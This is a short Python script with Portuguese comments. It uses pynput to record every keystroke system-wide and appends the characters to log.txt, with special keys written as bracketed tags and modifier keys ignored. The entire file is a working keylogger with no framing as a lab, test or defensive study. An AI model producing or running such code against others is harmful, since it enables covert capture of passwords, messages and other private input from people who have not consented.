from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,    
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.cmd_l,
    keyboard.Key.caps_lock,
}

def on_press(Key):
    try:
        #se for uma tecla normal, (letra, numero, simbolo)
       
        with open("log.txt", "a", encoding="utf-8") as f:
             f.write(Key.char)
    except AttributeError:
        #se for uma tecla especial
        with open("log.txt", "a", encoding="utf-8") as f:
            if Key == keyboard.Key.space:
                f.write(" ")
            elif Key == keyboard.Key.enter:
                f.write("\n")
            elif Key == keyboard.Key.tab:
                f.write("\t")
            elif Key == keyboard.Key.backspace:
                f.write(" ")
            elif Key == keyboard.Key.delete:
                f.write(" ")
            elif Key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif Key in IGNORAR:
                pass
            else:
                f.write(f" [{Key}] ")

with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
